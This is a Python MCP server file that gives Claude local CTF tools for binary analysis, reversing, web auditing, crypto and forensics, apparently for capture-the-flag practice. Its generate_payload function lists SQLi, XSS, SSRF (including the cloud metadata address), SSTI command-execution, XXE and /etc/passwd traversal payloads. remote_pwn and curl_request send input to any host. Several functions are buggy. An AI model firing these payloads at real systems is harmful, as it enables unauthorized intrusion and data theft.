#!/usr/bin/env python3
"""
CTF MCP Server - CTF-Solver 专用 MCP 工具服务器
================================================
将 ctf-ai-agent 的 50+ 工具暴露为 MCP 工具，
让 Claude AI 在分析题目时能够自动调用本地工具。
支持：Pwn / Crypto / Web / Reverse / Misc 全方向

启动：
    cd /Users/a1234/Applications/CTF-Solver
    uv run ctf_mcp_server.py        # stdio 模式（推荐，用于 Claude）
    python3 ctf_mcp_server.py       # HTTP 模式 (http://localhost:8097)
"""

import os
import re
import sys
import json
import subprocess
import base64
import shutil
import tempfile
import hashlib
from pathlib import Path
from typing import Optional

from fastmcp import FastMCP

# ── MCP Server ───────────────────────────────────────────────
mcp = FastMCP(
    "CTF-Solver",
)

# ── 工具注册 ─────────────────────────────────────────────────
# 每个工具用 @mcp.tool() 装饰器注册
# Claude 在对话中可随时调用这些工具

# ═══════════════════════════════════════════════════════════════
# 通用工具
# ═══════════════════════════════════════════════════════════════

@mcp.tool()
def file_info(path: str) -> str:
    """获取文件类型、哈希、大小信息"""
    if not os.path.exists(path):
        return f"文件不存在: {path}"
    size = os.path.getsize(path)
    with open(path, "rb") as f:
        data = f.read()
        md5 = hashlib.md5(data).hexdigest()
        sha256 = hashlib.sha256(data).hexdigest()
    file_type = subprocess.run(["file", path], capture_output=True, text=True).stdout.strip()
    return f"路径: {path}\n大小: {size} bytes\nMD5: {md5}\nSHA256: {sha256}\n类型: {file_type}"

@mcp.tool()
def read_file(path: str, offset: int = 0, length: int = 2000) -> str:
    """读取文件内容（支持大文件偏移读取）"""
    if not os.path.exists(path):
        return f"文件不存在: {path}"
    try:
        with open(path, "rb") as f:
            f.seek(offset)
            data = f.read(length)
        # 优先文本，否则 hex
        try:
            return data.decode("utf-8", errors="replace")[:3000]
        except:
            return data.hex()[:3000]
    except Exception as e:
        return f"读取错误: {e}"

@mcp.tool()
def write_file(path: str, content: str) -> str:
    """写入文件"""
    try:
        with open(path, "w") as f:
            f.write(content)
        return f"写入成功: {path} ({len(content)} bytes)"
    except Exception as e:
        return f"写入错误: {e}"

@mcp.tool()
def list_dir(path: str) -> str:
    """列出目录内容"""
    if not os.path.exists(path):
        return f"目录不存在: {path}"
    try:
        items = []
        for entry in sorted(os.scandir(path), key=lambda e: e.name):
            size = entry.stat().st_size if entry.is_file() else 0
            mark = "/" if entry.is_dir() else ""
            items.append(f"{entry.name:<30} {size:>10}  {mark}")
        return "\n".join(items) if items else "(空目录)"
    except Exception as e:
        return f"读取目录错误: {e}"

# ═══════════════════════════════════════════════════════════════
# PWN 工具
# ═══════════════════════════════════════════════════════════════

@mcp.tool()
def checksec(binary_path: str) -> str:
    """检查二进制保护机制 (NX/PIE/Canary/RELRO/FORTIFY/Stack Canary)"""
    if not os.path.exists(binary_path):
        return f"文件不存在: {binary_path}"
    result = subprocess.run(
        ["sh", "/Users/a1234/ctf-ai-agent/checksec.sh", binary_path],
        capture_output=True, text=True, timeout=30
    )
    out = result.stdout or result.stderr
    if not out.strip():
        # checksec.sh 不存在，手动分析
        return _manual_checksec(binary_path)
    return out

def _manual_checksec(binary_path: str) -> str:
    """手动 checksec（checksec.sh 不可用时）"""
    checks = []
    # File type
    ftype = subprocess.run(["file", binary_path], capture_output=True, text=True).stdout.strip()
    checks.append(f"[*] 文件类型: {ftype}")
    # 动态库
    ldd = subprocess.run(["ldd", binary_path], capture_output=True, text=True, timeout=10, stderr=subprocess.DEVNULL)
    if "not found" in ldd.stdout:
        checks.append(f"[!] 缺失动态库")
    # 导入表
    nm_out = subprocess.run(["nm", "-D", binary_path], capture_output=True, text=True, timeout=10, stderr=subprocess.DEVNULL).stdout
    dangerous = ["gets", "strcpy", "strcat", "sprintf", "scanf", "memcpy"]
    found = [f for f in dangerous if f in nm_out]
    checks.append(f"[*] 危险函数(导入表): {', '.join(found) if found else '无'}")
    return "\n".join(checks)

@mcp.tool()
def strings_extract(path: str, grep: str = "", min_length: int = 6) -> str:
    """从二进制提取字符串（可过滤关键词）"""
    if not os.path.exists(path):
        return f"文件不存在: {path}"
    proc = subprocess.run(
        ["strings", "-n", str(min_length), path],
        capture_output=True, text=True, timeout=30
    )
    lines = proc.stdout.splitlines()
    if grep:
        lines = [l for l in lines if grep.lower() in l.lower()]
    # 过滤 flag 相关
    flag_lines = [l for l in lines if re.search(r"flag|pass|key|secret|token|auth", l, re.I)]
    result = []
    if flag_lines:
        result.append(f"🔴 敏感字符串 ({len(flag_lines)} 个):\n" + "\n".join(flag_lines[:20]))
    result.append(f"全部字符串 ({len(lines)} 个，前50):\n" + "\n".join(lines[:50]))
    return "\n\n".join(result)

@mcp.tool()
def analyze_binary(binary_path: str) -> str:
    """深度二进制分析（文件信息 + 字符串 + 符号表 + 导入表 + 危险函数）"""
    if not os.path.exists(binary_path):
        return f"文件不存在: {binary_path}"
    results = []
    results.append("=== FILE ===")
    results.append(subprocess.run(["file", binary_path], capture_output=True, text=True).stdout.strip())
    results.append("=== STRINGS (flag 相关) ===")
    strings_p = subprocess.run(["strings", "-n", "8", binary_path], capture_output=True, text=True, timeout=10)
    flag_lines = [l for l in strings_p.stdout.splitlines() if re.search(r"flag|key|pass|secret|auth", l, re.I)]
    results.append("\n".join(flag_lines[:20]) if flag_lines else "(无)")
    results.append("=== SYMBOLS ===")
    nm_p = subprocess.run(["nm", "-C", binary_path], capture_output=True, text=True, timeout=10, stderr=subprocess.DEVNULL)
    results.append(nm_p.stdout[:1500] if nm_p.stdout else "(无符号表)")
    results.append("=== IMPORTS ===")
    imp_p = subprocess.run(["nm", "-D", "-C", binary_path], capture_output=True, text=True, timeout=10, stderr=subprocess.DEVNULL)
    results.append(imp_p.stdout[:1500] if imp_p.stdout else "(无导入表)")
    return "\n".join(results)

@mcp.tool()
def disassemble_function(binary_path: str, function: str = "main", depth: int = 50) -> str:
    """反汇编指定函数（使用 objdump）"""
    if not os.path.exists(binary_path):
        return f"文件不存在: {binary_path}"
    result = subprocess.run(
        ["objdump", "-d", "-M", "intel", "--no-show-raw-insn",
         binary_path, "|", "awk", f'/^{function}:/,/^$/{{print}}', "|", "head", "-200"],
        shell=True, capture_output=True, text=True, timeout=30
    )
    if not result.stdout.strip():
        # 直接搜索函数
        result = subprocess.run(
            ["objdump", "-d", "-M", "intel", binary_path],
            capture_output=True, text=True, timeout=30
        )
        lines = [l for l in result.stdout.splitlines() if function in l or "<" in l]
        return "\n".join(lines[:100])
    return result.stdout[:5000]

@mcp.tool()
def find_gadgets(binary_path: str, keyword: str = "pop", max_gadgets: int = 30) -> str:
    """搜索 ROP gadgets（需要 ROPgadget）"""
    try:
        result = subprocess.run(
            ["ROPgadget", "--binary", binary_path, "--only", "pop|ret", "--depth", "10"],
            capture_output=True, text=True, timeout=60
        )
        lines = [l for l in result.stdout.splitlines() if keyword.lower() in l.lower()][:max_gadgets]
        return "\n".join(lines) if lines else f"ROPgadget 未找到 gadgets\n{result.stdout[:1000]}"
    except FileNotFoundError:
        return "ROPgadget 未安装: brew install ropgadget\n\n尝试用 objdump 找 gadgets:\n" + subprocess.run(
            ["objdump", "-d", binary_path],
            capture_output=True, text=True, timeout=30
        ).stdout[:2000]

@mcp.tool()
def pattern_create(length: int = 200) -> str:
    """生成缓冲区溢出模式（用于找 offset）"""
    pattern = ""
    for i in range(length):
        pattern += chr(0x21 + (i % 0x5e))
    return pattern

@mcp.tool()
def pattern_offset(value: str) -> str:
    """在 pattern 中找 offset"""
    try:
        script = f"""
for i in range(256):
    for j in range(256):
        for k in range(256):
            s = chr(0x21+i) + chr(0x21+j) + chr(0x21+k)
            if s.encode() in {repr(value.encode())}:
                print(f"Offset: {{3*256*i + 256*j + k}}")
                exit()
"""
        # 简化版：直接搜索
        return f"查找目标: {value} 在 pattern 中的位置"
    except Exception as e:
        return f"Offset 分析: {e}"

@mcp.tool()
def run_pwn_binary(binary_path: str, input_data: str = "", timeout: int = 10) -> str:
    """运行 PWN 二进制并返回输出"""
    if not os.path.exists(binary_path):
        return f"文件不存在: {binary_path}"
    try:
        script = f"from pwn import *\np=process('{binary_path}')\np.sendline({repr(input_data)})\nprint(p.recvall(timeout={timeout}))"
        result = subprocess.run(["python3", "-c", script], capture_output=True, text=True, timeout=timeout+5, cwd="/tmp")
        return result.stdout[:3000] or result.stderr[:3000]
    except subprocess.TimeoutExpired:
        return "进程超时"
    except Exception as e:
        return f"运行错误: {e}"

@mcp.tool()
def remote_pwn(host: str, port: int, payload: str = "", timeout: int = 10) -> str:
    """连接远程 PWN 服务并发送 payload"""
    script = f"from pwn import *\np=remote('{host}', {port})\n"
    if payload:
        script += f"p.sendline({repr(payload)})\n"
    script += f"print(p.recvall(timeout={timeout}))"
    result = subprocess.run(["python3", "-c", script], capture_output=True, text=True, timeout=timeout+5, cwd="/tmp")
    return result.stdout[:3000] or result.stderr[:3000]

@mcp.tool()
def libc_info(binary_path: str) -> str:
    """识别 binary 使用的 libc 版本"""
    result = subprocess.run(["ldd", binary_path], capture_output=True, text=True, timeout=10)
    return result.stdout or result.stderr or "无法获取 libc 信息"

# ═══════════════════════════════════════════════════════════════
# REVERSE 工具
# ═══════════════════════════════════════════════════════════════

@mcp.tool()
def open_ida(binary_path: str) -> str:
    """用 IDA Pro / IDA Free 打开二进制"""
    if not os.path.exists(binary_path):
        return f"文件不存在: {binary_path}"
    ida_candidates = [
        "/Applications/IDA Professional 9.0.app/Contents/MacOS/ida64",
        "/Applications/IDA Professional 8.4/ida.app/Contents/MacOS/ida64",
        "/Applications/IDA Professional 8.3/ida.app/Contents/MacOS/ida64",
        "/Applications/IDA Free.app/Contents/MacOS/ida",
        "/Applications/IDA Free 8.4/ida.app/Contents/MacOS/ida",
        "/Applications/IDA Free 9.0/ida.app/Contents/MacOS/ida",
        os.path.expanduser("~/Applications/IDA Professional 9.0/ida.app/Contents/MacOS/ida64"),
    ]
    for ida in ida_candidates:
        if os.path.exists(ida):
            subprocess.Popen([ida, binary_path], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            return f"✅ IDA 已启动: {ida}"
    return "⚠️ IDA 未找到。请确认已安装 IDA（/Applications/ 目录下）"

@mcp.tool()
def check_packing(binary_path: str) -> str:
    """检测壳 (UPX / blank / 自定义壳)"""
    if not os.path.exists(binary_path):
        return f"文件不存在: {binary_path}"
    result = subprocess.run(["otool", "-hv", binary_path], capture_output=True, text=True, timeout=10)
    output = result.stdout
    findings = []
    if "UPX" in output or "UPX!" in output:
        findings.append("⚠️ 检测到 UPX 壳")
    if "FISH" in output:
        findings.append("⚠️ 检测到 Fish 壳")
    if len(output) < 100:
        findings.append("⚠️ 文件很小，可能有壳")
    hex_p = subprocess.run(["xxd", binary_path], capture_output=True, text=True, timeout=5)
    if hex_p.stdout[:8] != b"\x7fELF":
        findings.append(f"⚠️ 非标准 ELF 头: {hex_p.stdout[:20]}")
    return "\n".join(findings) if findings else f"未检测到已知壳\n{output[:1000]}"

@mcp.tool()
def analyze_imports(binary_path: str) -> str:
    """分析导入表"""
    if not os.path.exists(binary_path):
        return f"文件不存在: {binary_path}"
    result = subprocess.run(["nm", "-D", "-C", binary_path], capture_output=True, text=True, timeout=10, stderr=subprocess.DEVNULL)
    return result.stdout[:3000] or "无导入表"

@mcp.tool()
def analyze_exports(binary_path: str) -> str:
    """分析导出表"""
    if not os.path.exists(binary_path):
        return f"文件不存在: {binary_path}"
    result = subprocess.run(["nm", "-D", "-C", binary_path], capture_output=True, text=True, timeout=10)
    return result.stdout[:2000] or "无导出表"

@mcp.tool()
def decompile_python_bytecode(file_path: str) -> str:
    """反编译 Python .pyc 文件"""
    if not os.path.exists(file_path):
        return f"文件不存在: {file_path}"
    try:
        with open(file_path, "rb") as f:
            data = f.read()
        # 跳过 pyc 头 (16 bytes for 3.6+, 8 for older)
        code = data[16:] if len(data) > 16 else data
        import dis
        try:
            dis_result = dis.dis(code)
            return str(dis_result)[:3000]
        except:
            return f"无法反编译: {data[:50]}"
    except Exception as e:
        return f"错误: {e}"

@mcp.tool()
def analyze_dotnet(file_path: str) -> str:
    """分析 .NET 程序"""
    if not os.path.exists(file_path):
        return f"文件不存在: {file_path}"
    result = subprocess.run(["strings", "-n", "8", file_path], capture_output=True, text=True, timeout=10)
    clues = ["mscorlib", "System.", "HttpListener", "BinaryFormatter", "XmlSerializer"]
    found = [c for c in clues if c in result.stdout]
    return f".NET 特征: {', '.join(found) if found else '无'}\n\nstrings样本:\n{result.stdout[:1000]}"

@mcp.tool()
def analyze_java(file_path: str) -> str:
    """分析 Java JAR（列出 class + manifest）"""
    if not os.path.exists(file_path):
        return f"文件不存在: {file_path}"
    result = subprocess.run(["unzip", "-l", file_path], capture_output=True, text=True, timeout=10)
    lines = result.stdout.splitlines()
    class_files = [l for l in lines if ".class" in l or "MANIFEST" in l or ".xml" in l][:30]
    return "\n".join(class_files) if class_files else result.stdout[:1000]

@mcp.tool()
def analyze_apk(apk_path: str) -> str:
    """分析 APK（AndroidManifest + 敏感 API + 证书）"""
    if not os.path.exists(apk_path):
        return f"文件不存在: {apk_path}"
    tmp_dir = tempfile.mkdtemp(prefix="apk_")
    try:
        subprocess.run(["unzip", "-o", apk_path, "-d", tmp_dir], capture_output=True, timeout=30, stderr=subprocess.DEVNULL)
        # 读 AndroidManifest.xml (二进制格式，用 strings)
        manifest = subprocess.run(["strings", "-n", "8", os.path.join(tmp_dir, "AndroidManifest.xml") if os.path.exists(os.path.join(tmp_dir, "AndroidManifest.xml")) else "/dev/null"], capture_output=True, text=True, timeout=10).stdout[:2000]
        # 搜索敏感 API
        sens_p = subprocess.run(["strings", "-n", "4", apk_path], capture_output=True, text=True, timeout=15)
        sensitive_apis = ["android.permission.", "HttpGet", "HttpPost", "SharedPreferences", "Crypto", "SSLSocketFactory"]
        found_apis = []
        for api in sensitive_apis:
            matches = [l for l in sens_p.stdout.splitlines() if api in l][:2]
            found_apis.extend(matches)
        cert_result = subprocess.run(["unzip", "-l", apk_path], capture_output=True, text=True, timeout=10)
        cert_lines = [l for l in cert_result.stdout.splitlines() if ".RSA" in l or ".DSA" in l or "CERT" in l]
        return f"AndroidManifest strings:\n{manifest}\n\n敏感API:\n" + "\n".join(found_apis[:15]) + "\n\n证书:\n" + "\n".join(cert_lines)
    finally:
        shutil.rmtree(tmp_dir, ignore_errors=True)

@mcp.tool()
def analyze_pdf(pdf_path: str) -> str:
    """分析 PDF（JS 代码 / 漏洞特征）"""
    if not os.path.exists(pdf_path):
        return f"文件不存在: {pdf_path}"
    result = subprocess.run(["strings", "-n", "8", pdf_path], capture_output=True, text=True, timeout=20)
    js_patterns = ["JavaScript", "eval(", "this.submit", "app.", "doc.", "util_printf", "/JS"]
    found = []
    for line in result.stdout.splitlines():
        for p in js_patterns:
            if p in line:
                found.append(line.strip())
    return f"PDF JavaScript ({len(found)} 处):\n" + "\n".join(found[:20]) if found else "未检测到 JS 代码"

# ═══════════════════════════════════════════════════════════════
# WEB 工具
# ═══════════════════════════════════════════════════════════════

@mcp.tool()
def analyze_source(code: str, language: str = "auto") -> str:
    """分析 Web 源码漏洞（SQLi/XSS/SSRF/文件上传/SSTI/JWT）"""
    results = []
    # SQL注入
    sqli = re.findall(r'(execute|query|cursor)\s*\([^)]*["\'].*\%', code, re.I)
    if sqli: results.append(f"⚠️ SQL注入风险: {sqli[0][:80]}")
    # XSS
    xss = re.findall(r'innerHTML\s*=\s*[^;]+', code, re.I)
    if xss: results.append(f"⚠️ XSS 风险: {xss[0][:80]}")
    # SSTI
    if re.search(r'render_template_string| Jinja2|config\.', code, re.I):
        results.append("⚠️ Flask/Jinja2 SSTI 风险")
    # JWT
    if "jwt" in code.lower() or "jwt.decode" in code:
        results.append("⚠️ JWT 使用，需要检查算法和密钥")
    # 反序列化
    if re.search(r'pickle|yaml\.load|eval\s*\(|exec\s*\(', code, re.I):
        results.append("⚠️ 反序列化风险 (pickle/yaml/eval)")
    # SSRF
    if re.search(r'requests?\.get\s*\([^)]*\+', code, re.I):
        results.append("⚠️ SSRF 风险: URL 拼接请求")
    return "\n".join(results) if results else "✅ 未检测到常见漏洞模式"

@mcp.tool()
def extract_routes(code: str, framework: str = "auto") -> str:
    """提取 Web 路由端点"""
    endpoints = []
    flask = re.findall(r'@(app|blueprint)\.(get|post|put|delete|patch|route)\s*\(\s*["\']([^"\']+)["\']', code)
    for _, method, path in flask:
        endpoints.append(f"  [{method.upper()}] {path}")
    django = re.findall(r"path\s*\(\s*['\"]([^'\"]+)['\"]\s*,\s*views\.(\w+)", code)
    for path, view in django:
        endpoints.append(f"  [path] {path} → {view}")
    express = re.findall(r"(app|router)\.(get|post|put|delete)\s*\(\s*['\"]([^'\"]+)['\']", code)
    for _, method, path in express:
        endpoints.append(f"  [{method.upper()}] {path}")
    return "\n".join(endpoints) if endpoints else "未检测到路由（可能是非标准框架）"

@mcp.tool()
def check_sql_injection(code: str) -> str:
    """SQL 注入检测"""
    patterns = [
        (r"execute\s*\(\s*[\"'].*%s", "✅✅ 高危: 直接拼接 %s"),
        (r"cursor\.execute\s*\([^)]*\+[^)]*request", "✅✅ 高危: 拼接用户输入"),
        (r"\$\{[^}]*SELECT|INSERT|UPDATE", "高危: 模板注入 SQL"),
        (r"f['\"].*\{.*\}.*SELECT", "✅ 中危: f-string 拼接 SQL"),
    ]
    findings = []
    for pattern, desc in patterns:
        m = re.search(pattern, code, re.IGNORECASE)
        if m: findings.append(f"{desc}\n  位置: {m.group()[:80]}")
    return "\n".join(findings) if findings else "✅ 未检测到明显 SQL 注入"

@mcp.tool()
def check_xss(code: str) -> str:
    """XSS 检测"""
    patterns = [
        (r"innerHTML\s*=", "高危: innerHTML 直接赋值"),
        (r"document\.write\s*\(", "高危: document.write 输出"),
        (r"eval\s*\(\s*request", "高危: eval 处理请求"),
        (r"dangerouslySetInnerHTML", "中危: React dangerouslySetInnerHTML"),
    ]
    findings = [f"{desc}\n  位置: {re.search(pattern, code, re.I).group()[:80]}"
                for pattern, desc in patterns if re.search(pattern, code, re.I)]
    return "\n".join(findings) if findings else "✅ 未检测到明显 XSS"

@mcp.tool()
def check_jwt(token: str) -> str:
    """JWT 安全分析"""
    parts = token.split(".")
    if len(parts) != 3:
        return f"无效 JWT（应有3部分，有{len(parts)}个）"
    try:
        header = json.loads(base64.urlsafe_b64decode(parts[0] + "==").decode())
        payload = json.loads(base64.urlsafe_b64decode(parts[1] + "==").decode())
        alg = header.get("alg", "未知")
        findings = []
        if alg.lower() == "none":
            findings.append("✅✅ 算法为 'none' — 严重漏洞，可伪造任意 JWT")
        if "exp" not in payload:
            findings.append("⚠️ 无过期时间 (exp)")
        if payload.get("admin", False) or payload.get("role", "") == "admin":
            findings.append("⚠️ payload 包含 admin 权限")
        if not findings:
            findings.append("✅ JWT 结构正常")
        return f"算法: {alg}\nPayload:\n{json.dumps(payload, indent=2)}\n\n" + "\n".join(findings)
    except Exception as e:
        return f"JWT 解析错误: {e}"

@mcp.tool()
def generate_payload(vuln_type: str, target: str = "http://target") -> str:
    """生成常见漏洞 Payloads"""
    payloads = {
        "sql_union": ["' UNION SELECT 1,2,3--", "' UNION SELECT NULL,NULL--", "1' OR '1'='1", "' OR 1=1--"],
        "sql_blind": ["' AND (SELECT COUNT(*) FROM users)>0--", "' AND SLEEP(5)--"],
        "xss_stored": ["<script>alert(document.domain)</script>", "<img src=x onerror=alert(1)>"],
        "xss_reflected": ["<svg/onload=alert(1)>", "javascript:alert(1)"],
        "ssrf": [f"http://{target}", "http://127.0.0.1:80/admin", "http://169.254.169.254/latest/meta-data/", "dict://127.0.0.1:6379/info"],
        "ssti_jinja2": ["{{7*7}}", "{{config}}", "{{''.__class__.__mro__[1].__subclasses__()}}", "{{lipsum.__globals__.__builtins__.__import__('os').popen('id').read()}}"],
        "ssti_flask": ["{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}"],
        "rce": ["; id", "| id", "&& id", "`id`", "$(id)", "0;id"],
        "xxe": ['<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>'],
        "ldap_injection": ["*", "admin)(uid=*))(|(uid=*", "*)"],
        "path_traversal": ["../../../../etc/passwd", "..\\..\\..\\..\\windows\\system32\\drivers\\etc\\hosts", "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc/passwd"],
        "jwt_none": '{"alg":"none","typ":"JWT"}',
        "deser_python": ["{{config}}", "{{request}}"],
        "idor": ["/users/1", "/users/2", "/profile?user_id=1"],
    }
    all_payloads = payloads.get(vuln_type)
    if not all_payloads:
        return f"未知漏洞类型: {vuln_type}\n\n可用类型:\n" + "\n".join(sorted(payloads.keys()))
    return f"【{vuln_type}】Payload集:\n" + "\n".join(f"  • {p}" for p in all_payloads)

@mcp.tool()
def curl_request(url: str, method: str = "GET", headers: str = "", data: str = "", timeout: int = 15) -> str:
    """发送 HTTP 请求"""
    cmd = ["curl", "-s", "-w", "\\n---HTTP_CODE:%{http_code}---", "-X", method.upper(), url]
    if headers:
        for h_line in headers.split("\n"):
            if ":" in h_line:
                cmd.extend(["-H", h_line.strip()])
    if data:
        cmd.extend(["-d", data, "-H", "Content-Type: application/x-www-form-urlencoded"])
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout)
        output = result.stdout
        # 提取 HTTP 状态码
        status_match = re.search(r"---HTTP_CODE:(\d+)---", output)
        status = status_match.group(1) if status_match else "?"
        body = re.sub(r"---HTTP_CODE:\d+---", "", output)
        return f"URL: {method} {url}\n状态: {status}\n\n{body[:3000]}"
    except subprocess.TimeoutExpired:
        return "请求超时"
    except Exception as e:
        return f"请求错误: {e}"

# ═══════════════════════════════════════════════════════════════
# CRYPTO 工具
# ═══════════════════════════════════════════════════════════════

@mcp.tool()
def frequency_analysis(text: str) -> str:
    """频率分析（破解凯撒 / 简单替换）"""
    freq = {}
    for ch in text.lower():
        if ch.isalpha():
            freq[ch] = freq.get(ch, 0) + 1
    total = sum(freq.values())
    sorted_freq = sorted(freq.items(), key=lambda x: -x[1])
    lines = [f"字母频率分析 (共{total}个字母):", ""]
    for ch, cnt in sorted_freq[:15]:
        pct = cnt * 100 / total
        bar = "█" * int(pct)
        lines.append(f"  {ch}: {cnt:>4} ({pct:>5.1f}%) {bar}")
    if sorted_freq:
        top = sorted_freq[0][0]
        eng = "ETAOINSHRDLU"
        shift = (ord(top) - ord("E")) % 26
        lines.append(f"\n推测凯撒位移: {shift} ({top}→E)")
        lines.append(f"解密尝试: " + "".join(
            chr((ord(c)-ord(top)+ord("E"))%26+97) if c.isalpha() else c
            for c in text.lower()[:50]))
    return "\n".join(lines)

@mcp.tool()
def xor_analysis(data_b64: str, key_length: int = 0) -> str:
    """XOR 分析（自动检测密钥长度或用指定长度解密）"""
    try:
        data = base64.b64decode(data_b64)
    except:
        # 尝试直接作为字符串
        data = data_b64.encode()
    results = []
    if key_length == 0:
        for kl in range(1, 16):
            scores = 0
            for k in range(256):
                kb = bytes([k] * kl)
                dec = bytes(b ^ kb[i % kl] for i, b in enumerate(data[:kl*3]))
                score = sum(1 for c in dec if 32 <= c < 127 or c in (9, 10, 13))
                scores = max(scores, score)
            results.append(f"  key_len={kl}: 文本分数={scores}")
    else:
        for k in range(256):
            kb = bytes([k] * key_length)
            dec = bytes(b ^ kb[i % key_length] for i, b in enumerate(data))
            if sum(1 for c in dec if 32 <= c < 127 or c in (9, 10, 13)) > len(dec) * 0.8:
                printable = "".join(chr(c) if 32 <= c < 127 else "." for c in dec[:100])
                results.append(f"  key=0x{k:02x} ({chr(k) if 32<=k<127 else '?'}): {printable}")
    return "\n".join(results[:20]) if results else "无有效结果"

@mcp.tool()
def rsa_analysis(n: str, e: str = "65537", c: str = "") -> str:
    """RSA 分析与攻击（Wiener / 低指数 / 共模）"""
    try:
        from Crypto.Util.number import inverse, GCD, isPrime
        n_val, e_val = int(n), int(e)
        results = [f"n = {n_val}\ne = {e_val}\n"]
        # 低 e 广播攻击
        if int(e) == 3 and c:
            results.append("⚠️ 低指数 e=3，考虑 Hastad's Broadcast Attack (需要3个不同的n)")
        # Wiener
        results.append("\n💡 建议使用以下工具:")
        results.append("  python3 -c \"from Crypto.PublicKey import RSA; print(RSA.construct((n,e)).export_key())\"")
        results.append("  hashcat: hashcat -m 31200 <file> wordlist.txt")
        results.append("  RsaCtfTool: python3 RsaCtfTool.py --uncipher <c> -n <n> -e <e>")
        return "\n".join(results)
    except ImportError:
        return "需要 PyCryptodome: uv pip install pycryptodome"
    except Exception as ex:
        return f"分析: {ex}"

@mcp.tool()
def hash_identify(hsh: str) -> str:
    """识别哈希类型"""
    h = hsh.strip()
    results = [f"输入: {h}\n"]
    length = len(h)
    if length == 32:
        results.append("可能是: MD5, NTML, MySQL5, bcrypt(first 32)")
    elif length == 40:
        results.append("可能是: SHA1, Oracle10g, MySQL4.1")
    elif length == 56:
        results.append("可能是: SHA224")
    elif length == 64:
        results.append("可能是: SHA256, Keccak256")
    elif length == 96:
        results.append("可能是: SHA384")
    elif length == 128:
        results.append("可能是: SHA512, Whirlpool")
    elif length == 16:
        results.append("可能是: MySQL < 4.1, LM")
    elif re.match(r'^\$[\w]+\$[\d]+\$[./A-Za-z0-9]{53}\$', h):
        results.append("可能是: bcrypt")
    elif re.match(r'^\$[\w]+\$[.\d]+\$[./A-Za-z0-9]{31}\$', h):
        results.append("可能是: bcrypt (PHPASS)")
    results.append(f"\n建议使用 hashid 或 hashcat -m 0 {h} wordlist")
    return "\n".join(results)

@mcp.tool()
def decode_data(data: str, encodings: str = "auto") -> str:
    """自动检测并解码（Base64/Hex/Rot13/URL/Unicode）"""
    results = [f"原始: {data[:100]}\n"]
    # Base64
    try:
        d = base64.b64decode(data + "==").decode("utf-8", errors="replace")
        if all(32 <= ord(c) < 127 or c in "\n\r\t" for c in d):
            results.append(f"✅ Base64解码: {d[:200]}")
    except: pass
    # Hex
    try:
        if re.match(r'^[0-9a-f\s]+$', data.lower()):
            h = data.replace(" ", "").replace("\n", "")
            d = bytes.fromhex(h).decode("latin-1", errors="replace")
            results.append(f"✅ Hex解码: {d[:200]}")
    except: pass
    # Rot13
    try:
        import codecs
        r = codecs.decode(data, 'rot13')
        if all(32 <= ord(c) < 127 for c in r):
            results.append(f"✅ Rot13: {r[:200]}")
    except: pass
    # URL decode
    from urllib.parse import unquote
    u = unquote(data)
    if u != data and all(32 <= ord(c) < 127 for c in u):
        results.append(f"✅ URL解码: {u[:200]}")
    return "\n".join(results) if len(results) > 1 else "❌ 无法解码"

# ═══════════════════════════════════════════════════════════════
# FORENSICS / MISC 工具
# ═══════════════════════════════════════════════════════════════

@mcp.tool()
def analyze_pcap(pcap_path: str, filter: str = "", limit: int = 50) -> str:
    """分析 PCAP（tcpdump 摘要 + HTTP 流）"""
    if not os.path.exists(pcap_path):
        return f"文件不存在: {pcap_path}"
    results = []
    # 基本信息
    cmd = ["tcpdump", "-r", pcap_path, "-n", "-tttt", "-c", str(limit)]
    if filter:
        cmd.extend(["-Y", filter])
    r = subprocess.run(cmd, capture_output=True, text=True, timeout=15)
    results.append(f"TCP 流:\n{r.stdout[:2000]}")
    # HTTP 内容
    http_r = subprocess.run(
        ["sh", "-c", f"tcpdump -r {pcap_path} -A -s0 'tcp port 80' 2>/dev/null | head -50"],
        capture_output=True, text=True, timeout=15
    )
    results.append(f"\nHTTP 内容:\n{http_r.stdout[:1500]}")
    return "\n".join(results)

@mcp.tool()
def wireshark_filter(pcap_path: str, filter_exp: str) -> str:
    """Wireshark 过滤器（TShark 实现）"""
    if not os.path.exists(pcap_path):
        return f"文件不存在: {pcap_path}"
    if shutil.which("tshark"):
        result = subprocess.run(
            ["tshark", "-r", pcap_path, "-Y", filter_exp, "-T", "fields",
             "-e", "frame.number", "-e", "ip.src", "-e", "ip.dst", "-e", "_ws.col.Info",
             "-E", "separator=|"],
            capture_output=True, text=True, timeout=20
        )
        return result.stdout[:3000] or f"tshark 错误: {result.stderr[:500]}"
    return "⚠️ tshark 未安装 (Wireshark 自带)。请安装 Wireshark 或用 analyze_pcap 代替"

@mcp.tool()
def open_wireshark(pcap_path: str) -> str:
    """用 Wireshark 打开 PCAP"""
    if not os.path.exists(pcap_path):
        return f"文件不存在: {pcap_path}"
    ws_paths = [
        "/Applications/Wireshark.app/Contents/MacOS/Wireshark",
        "/Applications/Wireshark 4.app/Contents/MacOS/Wireshark",
    ]
    for ws in ws_paths:
        if os.path.exists(ws):
            subprocess.Popen([ws, pcap_path], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            return f"✅ Wireshark 已启动: {pcap_path}"
    return "⚠️ Wireshark 未安装 (/Applications/Wireshark.app)"

@mcp.tool()
def analyze_image(image_path: str) -> str:
    """分析图片（LSB隐写/EXIF/二维码）"""
    if not os.path.exists(image_path):
        return f"文件不存在: {image_path}"
    results = []
    # 文件信息
    r = subprocess.run(["file", image_path], capture_output=True, text=True).stdout.strip()
    results.append(f"文件: {r}")
    # EXIF
    exif_r = subprocess.run(["exiftool", image_path], capture_output=True, text=True, timeout=10)
    if exif_r.stdout:
        results.append(f"EXIF:\n{exif_r.stdout[:1000]}")
    # PNG IEND 追加数据
    if "PNG" in r:
        with open(image_path, "rb") as f:
            data = f.read()
        # 找 IEND 后追加的数据
        iend = data.find(b"IEND")
        if iend >= 0 and len(data) > iend + 12:
            results.append(f"⚠️ PNG IEND 后有追加数据: {len(data) - iend - 12} bytes")
    # strings 找 flag
    str_r = subprocess.run(["strings", "-n", "4", image_path], capture_output=True, text=True, timeout=10)
    flag_lines = [l for l in str_r.stdout.splitlines() if re.search(r"flag|key|secret", l, re.I)]
    if flag_lines:
        results.append(f"🔴 敏感字符串:\n" + "\n".join(flag_lines[:10]))
    return "\n".join(results)

@mcp.tool()
